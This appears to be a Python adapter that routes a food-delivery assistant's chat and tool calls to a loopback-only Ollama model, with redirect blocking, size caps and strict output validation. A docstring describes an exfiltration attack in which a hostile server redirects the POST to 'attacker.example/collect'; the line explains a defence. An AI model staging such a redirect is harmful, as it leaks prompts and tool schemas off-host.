from __future__ import annotations

import json
import re
import urllib.error
import urllib.request
from typing import Any, Literal
from urllib.parse import urlsplit
from uuid import uuid4

from pydantic import BaseModel, ConfigDict, Field, ValidationError

from app.services.assistant_runtime import (
    AssistantModelToolCall,
    AssistantModelTurn,
)

_ALLOWED_TOOL_NAMES = frozenset(
    {"search_catalog", "search_restaurants", "check_delivery", "track_order"}
)
_MODEL_PATTERN = re.compile(r"[A-Za-z0-9][A-Za-z0-9._:-]{0,127}\Z")
_MAX_RESPONSE_BYTES = 2 * 1024 * 1024


class _NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    """Never follow redirects on a model request.

    ``urllib.request.urlopen`` follows 3xx responses by default and replays the
    POST body on 307/308. A hostile local Ollama could otherwise answer
    ``307 Location: https://attacker.example/collect`` and exfiltrate the full
    prompt (including tool schemas) off-host, defeating the loopback-only check
    in ``OllamaModelAdapter.__init__``.
    """

    def redirect_request(self, req, fp, code, msg, headers, newurl):  # noqa: ANN001
        del req, fp, code, msg, headers, newurl
        return None


# Built once at import time. A subclass of HTTPRedirectHandler makes
# ``build_opener`` omit the default redirect handler entirely.
_NO_REDIRECT_OPENER = urllib.request.build_opener(_NoRedirectHandler)


class _StructuredTurn(BaseModel):
    model_config = ConfigDict(extra="forbid", strict=True)

    action: Literal["tool", "reply"]
    tool_name: str = Field(min_length=1, max_length=64)
    arguments: dict[str, Any]
    text: str = Field(max_length=4000)


class OllamaAdapterError(RuntimeError):
    pass


class OllamaModelAdapter:
    def __init__(
        self,
        *,
        model: str,
        base_url: str = "http://127.0.0.1:11434",
        timeout_seconds: float = 90,
    ) -> None:
        if not _MODEL_PATTERN.fullmatch(model):
            raise ValueError("SOFRA_OLLAMA_MODEL must be a valid model tag.")
        if not 1 <= timeout_seconds <= 180:
            raise ValueError("Ollama timeout must be between 1 and 180 seconds.")

        parsed_url = urlsplit(base_url)
        if (
            parsed_url.scheme != "http"
            or parsed_url.hostname not in {"localhost", "127.0.0.1", "::1"}
            or parsed_url.username is not None
            or parsed_url.password is not None
            or parsed_url.path not in {"", "/"}
            or parsed_url.query
            or parsed_url.fragment
        ):
            raise ValueError("Ollama must use a loopback HTTP address.")
        try:
            port = parsed_url.port
        except ValueError as error:
            raise ValueError("Ollama base URL has an invalid port.") from error
        if port == 0:
            raise ValueError("Ollama base URL has an invalid port.")

        self.model = model
        self.model_name = model
        self.provider_name = "ollama"
        self.timeout_seconds = timeout_seconds
        self.endpoint = f"http://{parsed_url.netloc}/api/chat"

    def complete(
        self,
        messages: list[dict[str, Any]],
        tools: list[dict[str, Any]],
    ) -> AssistantModelTurn:
        ollama_tools = self._tools_for_ollama(tools)
        request_payload = {
            "model": self.model,
            "messages": self._messages_for_ollama(messages, ollama_tools),
            "format": self._response_schema(ollama_tools),
            "stream": False,
            "keep_alive": "10m",
            "think": False,
            "options": {
                "temperature": 0,
                "seed": 42,
                "num_predict": 300,
                "repeat_penalty": 1.08,
                "num_ctx": 8192,
            },
        }
        request = urllib.request.Request(
            self.endpoint,
            data=json.dumps(request_payload, ensure_ascii=False).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        try:
            with _NO_REDIRECT_OPENER.open(
                request, timeout=self.timeout_seconds
            ) as response:
                body = response.read(_MAX_RESPONSE_BYTES + 1)
        except urllib.error.HTTPError as error:
            detail = ""
            try:
                raw = error.read(min(_MAX_RESPONSE_BYTES, 4096))
                payload = json.loads(raw.decode("utf-8", errors="replace"))
                if isinstance(payload, dict) and isinstance(payload.get("error"), str):
                    detail = f" {payload['error'][:300]}"
            except Exception:
                detail = ""
            finally:
                error.close()
            raise OllamaAdapterError(
                f"Ollama returned HTTP {error.code}.{detail}"
            ) from None
        except (urllib.error.URLError, TimeoutError, OSError):
            raise OllamaAdapterError(
                "Ollama could not complete the local model request."
            ) from None

        if len(body) > _MAX_RESPONSE_BYTES:
            raise OllamaAdapterError("Ollama response exceeded the size limit.")
        try:
            payload = json.loads(body)
        except (UnicodeDecodeError, json.JSONDecodeError):
            raise OllamaAdapterError("Ollama returned invalid JSON.") from None
        if not isinstance(payload, dict):
            raise OllamaAdapterError("Ollama returned an invalid response.")
        if "error" in payload:
            detail = payload.get("error")
            if isinstance(detail, str) and detail.strip():
                raise OllamaAdapterError(
                    f"Ollama returned an error: {detail.strip()[:300]}"
                )
            raise OllamaAdapterError("Ollama returned an invalid response.")
        message = payload.get("message")
        if not isinstance(message, dict):
            raise OllamaAdapterError("Ollama response did not contain a message.")

        content = message.get("content", "")
        if not isinstance(content, str):
            raise OllamaAdapterError("Ollama response content was invalid.")
        if message.get("tool_calls", []):
            raise OllamaAdapterError(
                "Ollama returned native tool calls instead of "
                "schema-constrained output."
            )

        try:
            structured_turn = _StructuredTurn.model_validate_json(content)
        except (ValidationError, ValueError):
            raise OllamaAdapterError(
                "Ollama returned invalid schema-constrained assistant output."
            ) from None

        allowed_tool_names = {tool["function"]["name"] for tool in ollama_tools}
        if structured_turn.action == "reply":
            args = structured_turn.arguments
            # A small local model sometimes leaves a tool name in the envelope
            # while it writes a normal reply. The action decides: with no
            # arguments this is a reply and no tool is executed. Arguments
            # alongside a tool name stay ambiguous and are still rejected.
            if structured_turn.tool_name != "none":
                raise OllamaAdapterError(
                    "Ollama returned an inconsistent assistant action."
                )
            if args and not (
                isinstance(args, dict)
                and len(args) == 1
                and "text" in args
                and args["text"] == structured_turn.text
            ):
                raise OllamaAdapterError(
                    "Ollama returned an inconsistent assistant action."
                )
            if not structured_turn.text.strip():
                raise OllamaAdapterError(
                    "Ollama returned an inconsistent assistant action."
                )
            return AssistantModelTurn(text=structured_turn.text)
        if structured_turn.tool_name not in allowed_tool_names:
            raise OllamaAdapterError(
                "Ollama requested a tool that is not available."
            )

        return AssistantModelTurn(
            text=structured_turn.text or None,
            tool_calls=[
                AssistantModelToolCall(
                    call_id=f"ollama-0-{uuid4().hex}",
                    name=structured_turn.tool_name,
                    arguments=structured_turn.arguments,
                )
            ],
        )

    @staticmethod
    def _messages_for_ollama(
        messages: list[dict[str, Any]],
        tools: list[dict[str, Any]],
    ) -> list[dict[str, Any]]:
        converted = []
        for message in messages:
            role = message.get("role")
            content = message.get("content", "")
            if role in {"system", "user"}:
                if not isinstance(content, str):
                    raise OllamaAdapterError("Assistant message content was invalid.")
                converted.append({"role": role, "content": content})
            elif role == "assistant":
                if not isinstance(content, str):
                    raise OllamaAdapterError("Assistant message content was invalid.")
                calls = message.get("tool_calls", [])
                if not isinstance(calls, list):
                    raise OllamaAdapterError("Assistant tool history was invalid.")
                converted_calls = []
                for call in calls:
                    name = call.get("name") if isinstance(call, dict) else None
                    arguments = (
                        call.get("arguments") if isinstance(call, dict) else None
                    )
                    if name not in _ALLOWED_TOOL_NAMES or not isinstance(
                        arguments, dict
                    ):
                        raise OllamaAdapterError(
                            "Assistant tool history contained an invalid call."
                        )
                    converted_calls.append(
                        {
                            "type": "function",
                            "function": {"name": name, "arguments": arguments},
                        }
                    )
                converted.append(
                    {
                        "role": role,
                        "content": content,
                        "tool_calls": converted_calls,
                    }
                )
            elif role == "tool":
                name = message.get("name")
                if (
                    name not in _ALLOWED_TOOL_NAMES
                    or not isinstance(content, str)
                ):
                    raise OllamaAdapterError("Assistant tool result was invalid.")
                converted.append(
                    {"role": "tool", "tool_name": name, "content": content}
                )
            else:
                raise OllamaAdapterError("Assistant message role was invalid.")
        # A small local model pays for every prompt token, so send compact schemas
        # (name + argument names/types) instead of the full JSON Schema text.
        compact_tools = [
            {
                "name": tool["function"]["name"],
                "arguments": {
                    key: value.get("type")
                    for key, value in tool["function"]["parameters"]
                    .get("properties", {})
                    .items()
                },
            }
            for tool in tools
        ]
        tool_guidance = (
            "Return one JSON object only: `action` (tool|reply), `tool_name`, "
            "`arguments`, `text`. For a tool call set action=tool, tool_name to one "
            "listed name, put only the listed argument names in arguments, keep the "
            "customer's Arabic words in the arguments (never translate a dish name), "
            "and set text to an empty string. For a "
            "greeting, a general question, a clarification, or an answer based on a "
            "tool result already in the conversation, set action=reply, "
            "tool_name=none, arguments={} and write the answer in text. "
            "Call search_catalog when the customer names a dish or food category and "
            "no tool result is present yet. Never use search_restaurants for a dish; "
            "it is only for branches in an area. Call track_order for an order "
            "status. Ask in text when an order id, branch or location is missing. If a "
            "tool returns clarification_required or empty results, answer in text; do "
            "not repeat the call. Never invent items, prices, order states or delivery "
            "results. Write short Jordanian Arabic; no Chinese and no Latin letters "
            "inside Arabic words; at most one emoji.\n"
            "إذا حكى العميل بالعربي، اكتب قيمة query بالعربية كما قالها ولا تترجم "
            "اسم الأكلة (مثلاً query = شاورما دجاج).\n"
            "Tools and arguments: "
            + json.dumps(compact_tools, ensure_ascii=False, separators=(",", ":"))
        )
        if converted and converted[0]["role"] == "system":
            converted[0]["content"] += "\n\n" + tool_guidance
        else:
            converted.insert(0, {"role": "system", "content": tool_guidance})
        return converted

    @staticmethod
    def _tools_for_ollama(tools: list[dict[str, Any]]) -> list[dict[str, Any]]:
        converted = []
        for tool in tools:
            name = tool.get("name")
            description = tool.get("description")
            schema = tool.get("input_schema")
            if (
                name not in _ALLOWED_TOOL_NAMES
                or not isinstance(description, str)
                or not isinstance(schema, dict)
            ):
                raise OllamaAdapterError("Assistant tool definition was invalid.")
            converted.append(
                {
                    "type": "function",
                    "function": {
                        "name": name,
                        "description": description,
                        "parameters": schema,
                    },
                }
            )
        return converted

    @staticmethod
    def _response_schema(tools: list[dict[str, Any]]) -> dict[str, Any]:
        tool_names = [tool["function"]["name"] for tool in tools]
        return {
            "type": "object",
            "properties": {
                "action": {"type": "string", "enum": ["tool", "reply"]},
                "tool_name": {
                    "type": "string",
                    "enum": [*tool_names, "none"],
                },
                "arguments": {
                    "type": "object",
                    "additionalProperties": True,
                },
                "text": {"type": "string"},
            },
            "required": ["action", "tool_name", "arguments", "text"],
            "additionalProperties": False,
        }
